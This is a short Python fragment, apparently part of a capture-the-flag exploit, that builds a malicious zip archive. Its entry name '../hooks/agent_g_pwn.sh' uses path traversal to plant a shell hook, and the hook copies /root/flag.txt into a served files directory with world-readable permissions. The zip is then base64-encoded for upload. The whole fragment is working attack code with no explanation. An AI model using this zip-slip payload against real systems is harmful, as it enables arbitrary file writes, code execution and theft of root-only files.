hook = """#!/bin/sh
cp /root/flag.txt /opt/app/files/agent_g_flag.txt 2>/dev/null
chmod 644 /opt/app/files/agent_g_flag.txt 2>/dev/null
"""

zbuf = io.BytesIO()
with zipfile.ZipFile(zbuf, "w") as z:
    z.writestr("../hooks/agent_g_pwn.sh", hook)
zip_b64 = base64.b64encode(zbuf.getvalue()).decode()
